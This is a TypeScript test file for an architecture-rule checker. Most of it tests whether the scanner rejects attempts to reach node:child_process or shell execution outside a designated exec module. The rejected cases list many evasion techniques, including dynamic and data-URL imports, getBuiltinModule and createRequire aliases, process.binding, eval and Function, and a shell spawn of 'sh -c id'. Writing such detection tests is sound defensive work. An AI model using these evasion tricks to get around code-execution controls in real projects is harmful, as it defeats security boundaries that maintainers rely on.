  const repo = fixture(t, "SUP-010", "per-runner-pnpm-install", "0019-per-runner-pnpm-install.md");
  const workflow = [
    toolWorkflow("bootstrap", [
      ...nodeToolStep("Install Deno", `\`superman-deno-bootstrap-${NODE_RUN_SUFFIX}\``),
      ...nodeToolStep("Install tools", `\`superman-\${tool}-bootstrap-${NODE_RUN_SUFFIX}\``),
      "      - name: Install denort via step env",
      "        env:",
      `          TOOL_DIR: \${{ runner.temp }}/superman-denort-bootstrap-\${{ github.run_id }}-\${{ github.run_attempt }}`,
      `        run: mkdir -p "\${TOOL_DIR:?TOOL_DIR required}"`,
    ]).trimEnd(),
    "  g6-slow:",
    "    runs-on: ubuntu-24.04",
    "    steps:",
    ...nodeToolStep("Install Archgate", `\`superman-archgate-g6-slow-${NODE_RUN_SUFFIX}\``),
    "",
  ].join("\n");
  repo.write(".github/workflows/ci.yml", workflow);
  const result = repo.check();
  assert.equal(result.status, 0, result.output);
});

test("the Deno declaration and build inputs are effective and protected", (t) => {
  const declaration = fixture(t, "SUP-001", "zero-runtime-deps", "0003-zero-runtime-deps-typescript-only.md");
  declaration.write(".superman/deno-bootstrap/types.d.ts", 'declare module "npm:chalk";\n');
  const declared = declaration.check();
  assert.equal(declared.status, 1, declared.output);
  assert.match(declared.output, /Third-party runtime import/u);

  const build = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  build.write(
    "deno.json",
    JSON.stringify({ compile: { name: "superman" }, tasks: { build: "deno compile --allow-all src/cli.ts" } }),
  );
  const built = build.check();
  assert.equal(built.status, 1, built.output);
  assert.match(built.output, /blanket permission/u);
});

function sup011Fixture(t: TestContext) {
  const repo = fixture(t, "SUP-011", "no-prose-comments", "0021-no-prose-comments.md");
  repo.write(".gitignore", ".archgate/rules.d.ts\n");
  repo.write(
    ".archgate/config.json",
    JSON.stringify({ domains: { superman: "SUP", workaround: "WRK" }, strict: true }),
  );
  return repo;
}

function workaroundAdr(id: string, title: string, files: string): string {
  return [
    "---",
    `id: ${id}`,
    `title: ${title}`,
    "domain: workaround",
    "rules: false",
    `files: ${files}`,
    "---",
    "",
    "Source: docs/adr/0021-no-prose-comments.md",
    "",
  ].join("\n");
}

test("SUP-011 passes a file with a prose comment when no comment baseline file exists", (t) => {
  const repo = sup011Fixture(t);
  repo.write("src/prose.ts", "// prose comment\nexport const a = 1;\n");
  const result = repo.check();
  assert.equal(result.status, 0, result.output);
  const summary = JSON.parse(result.stdout);
  assert.equal(summary.total, 1, result.output);
  assert.equal(summary.passed, 1, result.output);
});

test("SUP-005 scans hidden files, line terminators, YAML quotes and ambiguous JSX", (t) => {
  const makeRepo = () => {
    const repo = fixture(t, "SUP-005", "no-inline-suppression", "0004-no-waivers.md");
    repo.write(".gitignore", ".archgate/rules.d.ts\n");
    return repo;
  };

  const hidden = makeRepo();
  hidden.write(".superman/ci/hidden.ts", "export const ok = 1;\n");
  hidden.write(".github/workflows/hidden.yml", "name: ok\n");
  hidden.git("add", "--all");
  hidden.git("commit", "--quiet", "-m", "clean hidden base");
  assert.equal(hidden.check().status, 0);

  hidden.write(".superman/ci/hidden.ts", "// biome-ignore lint: fixture reason\ndebugger;\n");
  hidden.git("add", ".superman/ci/hidden.ts");
  const stagedTs = hidden.check(["--staged"]);
  assert.equal(stagedTs.status, 1, `staged ts: ${stagedTs.output}`);

  hidden.write(".superman/ci/hidden.ts", "export const ok = 1;\n");
  hidden.write(".github/workflows/hidden.yml", "name: ok # trivy:ignore:AVD-KSV-0014\n");
  hidden.git("add", "--all");
  const stagedYml = hidden.check(["--staged"]);
  assert.equal(stagedYml.status, 1, `staged yml: ${stagedYml.output}`);

  for (const sep of ["\r", "\r\n", "\u2028", "\u2029"]) {
    const term = makeRepo();
    term.write("src/term.ts", ["export const a = 1;", "// biome-ignore lint: fixture reason", "debugger;"].join(sep));
    const termResult = term.check();
    assert.equal(termResult.status, 1, `sep=${JSON.stringify(sep)}: ${termResult.output}`);
    assert.match(termResult.output, /src\/term\.ts.*2/u);
  }

  const yamlRepo = makeRepo();
  const inertYaml = ['quoted: &anc "first', "  # trivy:ignore:AVD-KSV-0014", '  last"', ""].join("\n");
  yamlRepo.write("config/anchored.yml", inertYaml);
  assert.equal(yamlRepo.check().status, 0, "inert anchored yaml");
  yamlRepo.write("config/anchored.yml", `${inertYaml}kind: "Pod # literal" # trivy:ignore:AVD-KSV-0014\n`);
  const activeYaml = yamlRepo.check();
  assert.equal(activeYaml.status, 1, `active anchored yaml: ${activeYaml.output}`);

  const jsxRepo = makeRepo();
  jsxRepo.write("src/ambiguous.tsx", "export const identity = <T,>(value: T) => value;\n");
  const jsxResult = jsxRepo.check();
  assert.equal(jsxResult.status, 2, `ambiguous jsx: ${jsxResult.output}`);
  assert.equal(JSON.parse(jsxResult.stdout).ruleErrors, 1, `ambiguous jsx: ${jsxResult.output}`);
});

test("SUP-011 refuses a staged workaround ADR whose scope matches no file", (t) => {
  const repo = sup011Fixture(t);
  repo.write("src/clean.ts", "export const a = 1;\n");
  repo.git("add", "--all");
  repo.git("commit", "--quiet", "-m", "clean base");

  repo.write(
    ".archgate/adrs/WRK-010-staged.md",
    workaroundAdr("WRK-010", "Staged dangling workaround", '["src/nonexistent.ts"]'),
  );
  repo.git("add", ".archgate/adrs/WRK-010-staged.md");
  const result = repo.check(["--staged"]);
  assert.equal(result.status, 1, result.output);
  assert.match(result.output, /matches no existing file/u);
});

test("SUP-011 refuses the staged deletion of a C# file that a workaround ADR scopes", (t) => {
  const repo = sup011Fixture(t);
  repo.write("src/Scoped.cs", "namespace Fixture;\n");
  repo.write(
    ".archgate/adrs/WRK-019-scoped.md",
    workaroundAdr("WRK-019", "Workaround for a deleted file", '["src/Scoped.cs"]'),
  );
  repo.git("add", "--all");
  repo.git("commit", "--quiet", "-m", "scoped base");

  repo.git("rm", "--quiet", "src/Scoped.cs");
  const result = repo.check(["--staged"]);
  assert.equal(result.status, 1, result.output);
  assert.match(result.output, /matches no existing file/u);
});

test("SUP-011 validates workaround ADRs and rejects dangling scope, wrong source, multi-scope and rules", (t) => {
  const valid = sup011Fixture(t);
  valid.write("src/exec.ts", "export const run = 1;\n");
  valid.write("src/gates/g1.ts", "export const g1 = 1;\n");
  valid.write(
    ".archgate/adrs/WRK-001-exec.md",
    [
      "---",
      "id: WRK-001",
      "title: Workaround for exec file",
      "domain: workaround",
      "rules: false",
      'files: ["src/exec.ts"]',
      "---",
      "",
      "Source: docs/adr/0021-no-prose-comments.md",
      "",
      "## Decision",
      "Pinned tool workaround for src/exec.ts.",
      "",
    ].join("\n"),
  );
  valid.write(
    ".archgate/adrs/WRK-002-gates.md",
    [
      "---",
      "id: WRK-002",
      "title: Workaround for gates folder",
      "domain: workaround",
      "rules: false",
      'files: ["src/gates/**"]',
      "---",
      "",
      "Source: docs/adr/0021-no-prose-comments.md",
      "",
      "## Decision",
      "Pinned tool workaround for src/gates.",
      "",
    ].join("\n"),
  );
  valid.write(
    ".archgate/adrs/WRK-008-shallow.md",
    [
      "---",
      "id: WRK-008",
      "title: Workaround for direct files in gates folder",
      'domain: "workaround"',
      "rules: false",
      'files: ["src/gates/*"]',
      "---",
      "",
      "Source: docs/adr/0021-no-prose-comments.md",
      "",
      "## Decision",
      "Pinned tool workaround for direct files in src/gates.",
      "",
    ].join("\n"),
  );
  const validResult = valid.check();
  assert.equal(validResult.status, 0, validResult.output);

  const invalidCases: readonly [string, string, Record<string, string>, RegExp][] = [
    [
      "dangling-scope",
      workaroundAdr("WRK-003", "Dangling workaround", '["src/missing.ts"]'),
      {},
      /matches no existing file/u,
    ],
    [
      "dangling-folder",
      workaroundAdr("WRK-011", "Dangling folder workaround", '["src/missing/**"]'),
      {},
      /matches no existing file/u,
    ],
    [
      "wrong-source",
      [
        "---",
        "id: WRK-004",
        "title: Wrong source workaround",
        "domain: workaround",
        "rules: false",
        'files: ["src/exec.ts"]',
        "---",
        "",
        "Source: docs/adr/0004-no-waivers.md",
        "",
      ].join("\n"),
      { "docs/adr/0004-no-waivers.md": "# Other ADR\n" },
      /0021-no-prose-comments\.md/u,
    ],
    [
      "multi-scope",
      workaroundAdr("WRK-005", "Multi scope workaround", '["src/exec.ts", "src/other.ts"]'),
      { "src/other.ts": "export const other = 1;\n" },
      /exactly one file or one folder/u,
    ],
    [
      "wildcard-scope",
      workaroundAdr("WRK-006", "Wildcard scope workaround", '["**/*.ts"]'),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "missing-files",
      [
        "---",
        "id: WRK-012",
        "title: Missing files workaround",
        "domain: workaround",
        "rules: false",
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /exactly one file or one folder/u,
    ],
    ["empty-files", workaroundAdr("WRK-013", "Empty files workaround", "[]"), {}, /exactly one file or one folder/u],
    [
      "blank-file-entry",
      workaroundAdr("WRK-014", "Blank entry workaround", '[""]'),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "negation-scope",
      workaroundAdr("WRK-015", "Negation scope workaround", '["!src/exec.ts"]'),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "root-globstar-scope",
      workaroundAdr("WRK-016", "Root globstar workaround", '["**"]'),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "extglob-scope",
      workaroundAdr("WRK-017", "Extglob scope workaround", '["src/(exec|other).ts"]'),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "rules-true-no-companion",
      [
        "---",
        "id: WRK-018",
        "title: Rules true without companion",
        "domain: workaround",
        "rules: true",
        'files: ["src/exec.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /rules: false/u,
    ],
    [
      "has-rules",
      [
        "---",
        "id: WRK-007",
        "title: Rules true workaround",
        "domain: workaround",
        "rules: true",
        'files: ["src/exec.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {
        ".archgate/adrs/WRK-007-has-rules.rules.ts":
          '/// <reference path="../rules.d.ts" />\nexport default { rules: {} } satisfies RuleSet;\n',
      },
      /rules: false|companion rule file/u,
    ],
    [
      "companion-with-false",
      workaroundAdr("WRK-009", "Companion file despite rules false", '["src/exec.ts"]'),
      {
        ".archgate/adrs/WRK-009-companion-with-false.rules.ts":
          '/// <reference path="../rules.d.ts" />\nexport default { rules: {} } satisfies RuleSet;\n',
      },
      /companion rule file/u,
    ],
  ];

  for (const [slug, adrText, extraFiles, expected] of invalidCases) {
    const bad = sup011Fixture(t);
    bad.write("src/exec.ts", "export const run = 1;\n");
    for (const [file, text] of Object.entries(extraFiles)) bad.write(file, text);
    const id = adrText.match(/^id:\s*(WRK-\d+)/mu)?.[1] ?? "WRK-099";
    bad.write(`.archgate/adrs/${id}-${slug}.md`, adrText);
    const badResult = bad.check();
    assert.equal(badResult.status, 1, `${slug}: ${badResult.output}`);
    assert.match(badResult.output, expected);
  }
});

const SUP002_NPM_LAUNCHER_ALLOWED_CASES: readonly Sup002Case[] = [
  {
    label: "npmLauncher.ts static string literals and template quasis with node:child_process",
    content: [
      "export const body = [",
      "  'import { spawnSync } from \"node:child_process\";',",
      "  'const cp = require(\"node:child_process\");',",
      "  'const dyn = await import(\"child_process\");',",
      '  "node:child_process",',
      "];",
      `export const render = (bin: string) => \`import { spawnSync } from "node:child_process";\\nconst target = \${JSON.stringify(bin)};\\n\`;`,
    ].join("\n"),
    status: 0,
  },
  {
    label: "npmLauncher.ts non-computed property keys and relative static import",
    content: [
      'import { RELEASE_VERSION } from "../version.ts";',
      'export const meta = { Deno: "literal-only", Reflect: "literal-only", process: "literal-only", require: "literal-only", version: RELEASE_VERSION };',
    ].join("\n"),
    status: 0,
  },
];

test("SUP-002 permits AST-reconciled node:child_process string literals in src/templates/npmLauncher.ts", (t) => {
  assertSup002Cases(t, SUP002_NPM_LAUNCHER_ALLOWED_CASES, "src/templates/npmLauncher.ts");
});

const SUP002_NPM_LAUNCHER_REJECTED_CASES: readonly Sup002Case[] = [
  {
    label: "executable static import from node:child_process",
    content: 'import { spawnSync } from "node:child_process";\nexport const fn = spawnSync;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable unused static import from child_process",
    content: 'import { spawnSync } from "child_process";\nexport const ok = 1;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable named re-export from node:child_process",
    content: 'export { spawnSync } from "node:child_process";\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable wildcard re-export from child_process",
    content: 'export * from "child_process";\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "static import from node:module (createRequire alias)",
    content: 'import { createRequire as mk } from "node:module";\nexport const fn = mk;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "static import from node:process (getBuiltinModule alias)",
    content: 'import { getBuiltinModule as load } from "node:process";\nexport const fn = load;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "static import from node:vm",
    content: 'import { runInThisContext } from "node:vm";\nexport const fn = runInThisContext;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "static import from node:worker_threads",
    content: 'import { Worker } from "node:worker_threads";\nexport const W = Worker;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "static import from node:inspector",
    content: 'import { Session } from "node:inspector";\nexport const S = Session;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "static import from plaintext data: URL",
    content: 'import mod from "data:text/javascript,export default 1";\nexport const m = mod;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "static import from base64 data: URL",
    content: 'import mod from "data:text/javascript;base64,ZXhwb3J0IGRlZmF1bHQgMTs=";\nexport const m = mod;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "static import from blob: URL",
    content: 'import mod from "blob:https://example.invalid/123";\nexport const m = mod;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "aliased createRequire imported from relative module",
    content: 'import { createRequire as mk } from "./helper.ts";\nexport const fn = mk;\n',
    expected: /createRequire reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "string-literal aliased getBuiltinModule imported from relative module",
    content: 'import { "getBuiltinModule" as load } from "./helper.ts";\nexport const fn = load;\n',
    expected: /getBuiltinModule reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "executable require('node:child_process')",
    content: 'export const cp = require("node:child_process");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "sequence-wrapped (0, require)('node:child_process')",
    content: 'export const cp = (0, require)("node:child_process");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable module.require('child_process')",
    content: 'const mod = { require: (id: string) => id };\nexport const cp = mod.require("child_process");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable createRequire('node:child_process')",
    content: 'const createRequire = (id: string) => id;\nexport const cp = createRequire("node:child_process");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable import.meta.resolve('node:child_process')",
    content: 'export const resolved = import.meta.resolve("node:child_process");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable dynamic import('node:child_process')",
    content: 'export const cp = import("node:child_process");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable dynamic import('./helper.ts')",
    content: 'export const cp = import("./helper.ts");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "partial-dynamic conditional import(true ? spec : './safe.ts')",
    content: 'export const cp = (spec: string) => import(true ? spec : "./safe.ts");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "partial-dynamic logical import(spec || './safe.ts')",
    content: 'export const cp = (spec: string) => import(spec || "./safe.ts");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "compound-assignment import((s += 'process'))",
    content: 'export const cp = (s: string) => import((s += "process"));\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "dynamic import of plaintext data: URL",
    content: 'export const cp = import("data:text/javascript,export default 1");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "dynamic import of base64 data: URL",
    content: 'export const cp = import("data:text/javascript;base64,ZXhwb3J0IGRlZmF1bHQgMTs=");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "dynamic import of blob: URL",
    content: 'export const cp = import("blob:https://example.invalid/launcher");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "folded dynamic import('node:' + 'child_process') fails closed on AST literal reconciliation",
    content: 'export const cp = import("node:" + "child_process");\n',
    expected: /Cannot reconcile blanked literal with AST/u,
    status: 2,
  },
  {
    label: "executable process.getBuiltinModule('node:child_process')",
    content: 'export const cp = process.getBuiltinModule("node:child_process");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "process.getBuiltinModule.call(process, 'node:fs')",
    content: 'export const cp = process.getBuiltinModule.call(process, "node:fs");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "destructured const { getBuiltinModule: load } = process",
    content: "const { getBuiltinModule: load } = process;\nexport const fn = load;\n",
    expected: /(?:getBuiltinModule|process) reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "Node global[k] dynamic lookup in npmLauncher.ts",
    content: "export const lookup = (k: string) => (global as unknown as Record<string, unknown>)[k];\n",
    expected: /global reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "Node global[k] dynamic lookup in runtime.ts",
    file: "src/templates/runtime.ts",
    content: "export const lookup = (k: string) => (global as unknown as Record<string, unknown>)[k];\n",
    expected: /global reference is not allowed in src\/templates\/runtime\.ts/u,
  },
  {
    label: "CommonJS module.constructor._load escape",
    content: "export const loader = (module as unknown as { constructor: { _load: unknown } }).constructor._load;\n",
    expected: /module reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "Node process.binding('spawn_sync') escape",
    content:
      'export const binding = (process as unknown as { binding: (id: string) => unknown }).binding("spawn_sync");\n',
    expected: /process reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "compound-assignment Deno[(s += 'Command')] in runtime.ts reports Deno.Command",
    file: "src/templates/runtime.ts",
    content: 'export const lookup = (s: string) => (Deno as unknown as Record<string, unknown>)[(s += "Command")];\n',
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "nullish-assignment g[k ??= 'Deno'] in runtime.ts is rejected",
    file: "src/templates/runtime.ts",
    content: 'export const lookup = (g: Record<string, unknown>, k?: string) => g[(k ??= "Deno")];\n',
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label: "logical-or assignment g[k ||= 'Deno'] in runtime.ts is rejected",
    file: "src/templates/runtime.ts",
    content: 'export const lookup = (g: Record<string, unknown>, k = "") => g[(k ||= "Deno")];\n',
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label:
      "chained nullish-assignment g[k ??= 'process'][m ??= 'getBuiltinModule']('node:fs') in npmLauncher.ts is rejected",
    content:
      'export const load = (g: Record<string, Record<string, (id: string) => unknown>>, k?: string, m?: string) => g[(k ??= "process")][(m ??= "getBuiltinModule")]("node:fs");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "nullish-assignment g[k ??= 'process'] member reference in npmLauncher.ts is rejected",
    content: 'export const p = (g: Record<string, unknown>, k?: string) => g[(k ??= "process")];\n',
    expected: /process reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "nullish-assignment composite callee (fn ??= g[m ??= 'require'])('node:fs') in npmLauncher.ts is rejected",
    content:
      'export const load = (g: Record<string, (id: string) => unknown>, fn?: (id: string) => unknown, m?: string) => (fn ??= g[(m ??= "require")])("node:fs");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "Reflect.get exhaustive key check rejects ??= assignment in npmLauncher.ts",
    content: 'export const v = (obj: object, k?: string) => Reflect.get(obj, (k ??= "safe"));\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "executable Reflect.get(..., 'node:child_process')",
    content: 'export const cp = Reflect.get({} as Record<string, unknown>, "node:child_process");\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "line comment containing from 'node:child_process'",
    content: '// from "node:child_process"\nexport const ok = 1;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "hashbang containing from 'node:child_process'",
    content: '#!/usr/bin/env deno // from "node:child_process"\nexport const ok = 1;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "template interpolation containing import('node:child_process')",
    content: `export const s = \`\${import("node:child_process")}\`;\n`,
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "template interpolation comment containing from 'node:child_process'",
    content: `export const s = \`\${/* from "node:child_process" */ 1}\`;\n`,
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "TypeScript import type from node:child_process fails closed",
    content:
      'import type { SpawnSyncReturns } from "node:child_process";\nexport const ok: SpawnSyncReturns<string> | number = 1;\n',
    expected: /Cannot reconcile blanked literal with AST/u,
    status: 2,
  },
  {
    label: "TypeScript export type from node:child_process fails closed",
    content: 'export type { SpawnSyncReturns } from "node:child_process";\nexport const ok = 1;\n',
    expected: /Cannot reconcile blanked literal with AST/u,
    status: 2,
  },
  {
    label: "TypeScript inline type specifier import { type ... } from node:child_process fails closed",
    content: 'import { type SpawnSyncReturns } from "node:child_process";\nexport const ok = 1;\n',
    expected: /Cannot reconcile blanked literal with AST/u,
    status: 2,
  },
  {
    label: "TypeScript value import used only in typeof is rejected as executable import",
    content:
      'import { spawnSync } from "node:child_process";\nexport type F = typeof spawnSync;\nexport const ok = 1;\n',
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "TypeScript typeof import('node:child_process') fails closed",
    content: 'export type T = typeof import("node:child_process");\nexport const ok = 1;\n',
    expected: /Cannot reconcile blanked literal with AST/u,
    status: 2,
  },
  {
    label: "TypeScript bare string-literal type 'node:child_process' fails closed",
    content: 'type T = "node:child_process";\nexport const ok: T | string = "ok";\n',
    expected: /Cannot reconcile blanked literal with AST/u,
    status: 2,
  },
  {
    label: "TypeScript string-literal type 'from \"node:child_process\"' fails closed",
    content: 'type T = \'from "node:child_process"\';\nexport const ok: T | string = "ok";\n',
    expected: /Cannot reconcile blanked literal with AST/u,
    status: 2,
  },
  {
    label: "TypeScript require string-literal union type fails closed",
    content:
      "type R = 'require(\"node:child_process\")' | 'import(\"child_process\")';\nexport const ok: R | number = 1;\n",
    expected: /Cannot reconcile blanked literal with AST/u,
    status: 2,
  },
  {
    label: "division-ambiguous regex in npmLauncher.ts fails closed",
    content:
      'const f = (_: TemplateStringsArray) => 1;\nexport const re = /f`x/g;\nexport const n = 1 /f`x/g`;\n// from "node:child_process"\nexport const end = ``;\n',
    expected: /Cannot reconcile AST regex literals/u,
    status: 2,
  },
  {
    label: "non-static dynamic import(spec) in npmLauncher.ts is rejected",
    content: "export const cp = (spec: string) => import(spec);\n",
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "non-static require(spec) in npmLauncher.ts is rejected",
    content: "export const cp = (spec: string) => require(spec);\n",
    expected: /child_process imported outside src\/exec\.ts/u,
  },
  {
    label: "cartesian dynamic import candidate overflow in npmLauncher.ts fails closed",
    content:
      'export const cp = (b: boolean) => import((b ? "a" : "b") + (b ? "c" : "d") + (b ? "e" : "f") + (b ? "g" : "h") + (b ? "i" : "j") + (b ? "k" : "l"));\n',
    expected: /String candidate expansion exceeded limit/u,
    status: 2,
  },
  {
    label: "33-branch require candidate overflow in npmLauncher.ts fails closed",
    content: `export const cp = (n: number, require: (id: string) => unknown) => require(${Array.from({ length: 33 }, (_, i) => `n === ${i} ? "./m${i}" :`).join(" ")} "./m33");\n`,
    expected: /String candidate expansion exceeded limit/u,
    status: 2,
  },
  {
    label: "shell: true inside npmLauncher.ts string literal remains forbidden",
    content: 'export const body = "spawnSync(bin, args, { shell: true })";\n',
    expected: /shell: true is not allowed/u,
  },
  {
    label: "Deno.Command inside npmLauncher.ts string literal remains forbidden",
    content: "export const body = 'new Deno.Command(\"x\")';\n",
    expected: /Deno\.Command outside the exec seam/u,
  },
  {
    label: "shell executable inside npmLauncher.ts string literal remains forbidden",
    content: 'export const body = \'new Deno.Command("sh", { args: ["-c", "id"] })\';\n',
    expected: /Deno shell-equivalent spawn is not allowed/u,
  },
  {
    label: "blanket -A permission inside npmLauncher.ts string literal remains forbidden",
    content: 'export const body = "deno run -A src/cli.ts";\n',
    expected: /Deno blanket permission grant is not allowed/u,
  },
  {
    label: "bare Reflect reference in npmLauncher.ts fails closed",
    content: "export const r = Reflect;\n",
    expected: /Reflect reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "bare eval reference in npmLauncher.ts fails closed",
    content: 'export const e = (0, eval)("1");\n',
    expected: /eval reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "bare Function reference in npmLauncher.ts fails closed",
    content: 'export const fn = new Function("return 1");\n',
    expected: /Function reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "bare globalThis reference in npmLauncher.ts fails closed",
    content: "export const g = globalThis;\n",
    expected: /globalThis reference is not allowed in src\/templates\/npmLauncher\.ts/u,
  },
  {
    label: "bare Deno reference in npmLauncher.ts fails closed",
    content: "export const d = Deno;\n",
    expected: /Deno reference outside the exec seam/u,
  },
  {
    label: "node:child_process string literal in src/templates/runtime.ts still fails",
    file: "src/templates/runtime.ts",
    content: "export const body = 'import { spawnSync } from \"node:child_process\";';\n",
    expected: /(?:child_process imported outside src\/exec\.ts|node:child_process is not a Deno spawn API)/u,
  },
  {
    label: "node:child_process string literal in src/templates/config.ts still fails",
    file: "src/templates/config.ts",
    content: "export const body = 'import { spawnSync } from \"node:child_process\";';\n",
    expected: /(?:child_process imported outside src\/exec\.ts|node:child_process is not a Deno spawn API)/u,
  },
  {
    label: "node:child_process string literal in src/exec.ts still fails deno-exec-boundary",
    file: "src/exec.ts",
    content: "export const body = 'import { spawnSync } from \"node:child_process\";';\n",
    expected: /node:child_process is not a Deno spawn API/u,
  },
];

test("SUP-002 fails closed on executable imports, comments, TS types, runtime globals, and non-npmLauncher files", (t) => {
  assertSup002Cases(t, SUP002_NPM_LAUNCHER_REJECTED_CASES, "src/templates/npmLauncher.ts");
});
